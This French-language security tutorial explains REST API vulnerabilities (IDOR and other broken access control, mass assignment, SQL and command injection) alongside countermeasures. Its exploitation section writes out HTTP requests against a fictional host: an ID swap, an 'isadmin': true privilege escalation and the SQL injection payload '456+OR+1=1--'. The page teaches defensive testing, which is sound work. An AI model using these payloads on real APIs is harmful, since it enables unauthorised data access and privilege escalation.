
## Description

Les **API REST** sont devenues très populaires dans les applications modernes, mais leur exposition et leur rôle dans l'échange de données en font des cibles privilégiées pour les attaquants. Il est crucial d'identifier et de comprendre les vulnérabilités spécifiques aux API pour garantir leur sécurité.

Nous allons distinguer trois principales vulnérabilités pour les API REST, notez qu'il en existe de nombreuses autres.

### Broken Access Control

Le **Broken Access Control** (ou simplement _Broken Access_) est une catégorie de vulnérabilités où un utilisateur parvient à effectuer des actions ou à ou visualiser des informations qu'il n'est pas censé pouvoir réaliser / voir.

Les API sont la plupart du temps protégées par un mécanisme d'authentification (vérifier qui vous êtes), l'étape ciblée ici est l'autorisation (vérifier ce que vous avez le droit de faire). Si cette configuration est mauvaise, incomplète ou tout simplement non implémentée, on parle de "Broken Access Control".

On peut distinguer plusieurs sous-catégences :

- **IDOR (Insecure Direct Object Reference)** : C'est la forme la plus courante. Un utilisateur peut accéder, modifier ou supprimer des ressources qui ne lui appartiennent pas, simplement en changeant l'identifiant de la ressource dans l'appel d'API (par exemple, remplacer `/utilisateur/456` par `/utilisateurs/123`).
- **BFLA (Broken Function Level Authorization)** : Un utilisateur de niveau inférieur (par exemple, un simple client) accède à des fonctions ou des endpoints réservés aux administrateurs (par exemple, un endpoint de suppression de ressource ou de modification des privilèges).
- **Information Disclosure** : L'API expose involontairement des informations sensibles (données personnelles, détails techniques, jetons de session) dans ses réponses. Cela se produit souvent par l'inclusion de champs qui ne devraient pas être visibles par l'utilisateur (ex: un endpoint de profil qui révèle le hash de mot de passe de l'utilisateur), ou alors causés par un manque de vérification de l'autorisation d'accès de l'information pour l'utilisateur qui réalise la requête.

### Mass Assignment

Lors de la modification ou de la création d'une donnée au travers d'une API REST, les développeurs peuvent, par commodité, laisser le framework mapper automatiquement les champs reçus dans le corps de la requête vers les attributs de l'objet ou de l'entité côté serveur. C'est le **Mass Assignment**.

La vulnérabilité survient lorsque l'attaquant inclut dans sa requête des champs qui ne devraient pas être modifiables par l'utilisateur, mais qui le sont en raison de cette affectation automatique. Par exemple, un utilisateur peut envoyer une requête pour mettre à jour son nom et son email. S'il ajoute dans le body de la requête un champ caché, comme `{"nom": "Jean", "email": "jean@mail.com", "isAdmin": true}`, et que le serveur applique aveuglément cette modification à l'objet utilisateur, il peut élever ses propres privilèges sans autorisation.

### Injection

Comme toute application Web, l'API REST est vulnérable aux vulnérabilités "classiques" d'injection si les données utilisateur ne sont pas correctement validées avant d'être traitées. Les injections permettent à l'attaquant d'insérer du code ou des commandes malveillantes dans le flux de données de l'API, qui sont ensuite exécutés par le système sous-jacent.

Les types d'injections les plus courants comprennent :

- **Injection SQL** : L'attaquant manipule un argument envoyé par l'API pour modifier la base de données, permettant souvent l'extraction de données sensibles, sa modification ou sa suppression.
- **Injection de Commandes (Command Injection)** : L'attaquant injecte des commandes du système d'exploitation dans des champs au travers de l'API qui sont ensuite passées à une fonction d'exécution de commande côté serveur (par exemple, `system()`, `exec()`, etc.).

## Prérequis

Connaissances :

- Connaissances de base du protocole HTTP.
- Fonctionnement des API

Outils :

- Accès à une console de navigateur ou à un outil de modification et/ou d’interception de requêtes (ex: BurpSuite).

## Conséquences

Les conséquences potentielles de ces attaques dépendent grandement du contexte dans lequel se trouve l'API REST du serveur vulnérable. Voici quelques exemples :

- **Exfiltration de données sensibles** : des données personnelles liées aux utilisateurs peuvent être récupérées par un attaquant ;
- **Élévation de privilèges** : un utilisateur sans droits particuliers va réussir à augmenter ses privilèges ;
- **Vol de compte** : les utilisateurs peuvent être visés par le vol de leur compte utilisateur si l'autorisation d'exécution d'une fonctionnalité n'est pas correctement vérifiée par l'application ;
- **Conséquences liées à la vulnérabilité sous-jacente** : dans le cas d'une injection, les impacts potentiels vont être liés directement à la vulnérabilité sous-jacente (injection SQL, XSS, etc.) plutôt qu'à l'API directement.

## Contres-mesures

Les contre-mesures suivantes peuvent être mises en œuvre :

- Ne pas faire confiance aux entrées utilisateur : une entrée utilisateur doit toujours être validée, nettoyée ou échappée avant d'être traitée ;
- Appliquer des règles d'authentification et d'autorisation stricte ;
- Appliquer le principe du moindre privilège aux utilisateurs de l'application.

## Exemples d'exploitation

### Broken Access Control

Cette exploitation montre comment un utilisateur (`userA`) peut accéder aux données d'un autre utilisateur (`userB`) en manipulant simplement l'identifiant dans l'URL.

Un utilisateur `userA` avec l'identifiant **456** tente de lire les détails de son propre compte via l'API :

```http
GET /api/users/456 HTTP/1.1
Host: rmp.local
Authorization: Bearer <token-userA>
```

On remarque que l'ID de l'utilisateur est présent dans le chemin. On tente alors de lire les détails d'un autre compte (`userB`) avec l'identifiant **123**.

```http
GET /api/users/123 HTTP/1.1
Host: rmp.local
Authorization: Bearer <token-userA>
```

L'API ne vérifie pas si le jeton de `userA` est autorisé à accéder à la ressource `123` et retourne les données de `userB` :

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 123,
    "username": "userB",
    "email": "userB@rmp.local",
    "isadmin": true,
    "token": "..."
    // ...
}
```

### Mass Assignment

Cette illustration montre comment un utilisateur standard peut élever ses privilèges en injectant un attribut sensible dans le corps de la requête.

Un utilisateur `userA` tente de mettre à jour son profil (username et email) via une requête `PUT` :

```http
PUT /api/user HTTP/1.1
Host: rmp.local
Content-Type: application/json
Authorization: Bearer <token-userA>

{
    "username": "userA",
    "email": "userA@rmp.local"
}
```

Aucun filtre sur les attributs envoyés n'existe. Cela rend possible la modification d'attributs que l'application n'autorise pas l'utilisateur à modifier. Dans notre cas, le champ `isadmin` est rajouté pour être placé à `true` :

```http
PUT /api/user HTTP/1.1
Host: rmp.local
Content-Type: application/json
Authorization: Bearer <token-userA>

{
    "username": "userA",
    "email": "userA@rmp.local",
    "isadmin": true
}
```

L'API traite tous les champs et met à jour les privilèges du client :

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 456,
    "username": "userA",
    "email": "userA@rmp.local",
    "isadmin": true
}
```

### Injection (Injection SQL)

Cette illustration montre comment une donnée non validée dans l'API peut être vulnérable à de l'injection SQL.

Un utilisateur `userA` avec l'identifiant **456** tente de lire les détails de son propre compte via l'API :

```http
GET /api/users/456 HTTP/1.1
Host: rmp.local
Authorization: Bearer <token-userA>
```

L'identifiant est directement concaténé dans une requête SQL sans échappement :

```sql
SELECT * FROM users WHERE id = 456;
```

L'attaquant utilise une chaîne qui exploite la requête SQL d'origine et rajoute une nouvelle condition pour extraire toutes les données :

```http
GET /api/users/456+OR+1=1-- HTTP/1.1
Host: rmp.local
Authorization: Bearer <token-userA>
```

Requête SQL générée côté serveur :

```sql
SELECT * FROM users WHERE id = 456 OR 1=1--;
```

La clause `WHERE` est maintenant toujours vraie, retournant tous les utilisateurs. Cela permer à l'API de retourner non seulement les utilisateurs dont l'id est 456, mais potentiellement tous les utilisateurs de la base de données.

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
  {"id": 456, "username": "userA", "email": "userA@rmp.local", "isadmin": false},
  {"id": 123, "username": "userB", "email": "userB@rmp.local", "isadmin": true},
  {"id": 789, "username": "userC", "email": "userC@rmp.local", "isadmin": false},
  {"id": 987, "username": "userD", "email": "userD@rmp.local", "isadmin": false},
  ...
]
```

## References

- [CWE-639](https://cwe.mitre.org/data/definitions/639.html)
- [PortSwigger](https://portswigger.net/web-security/api-testing)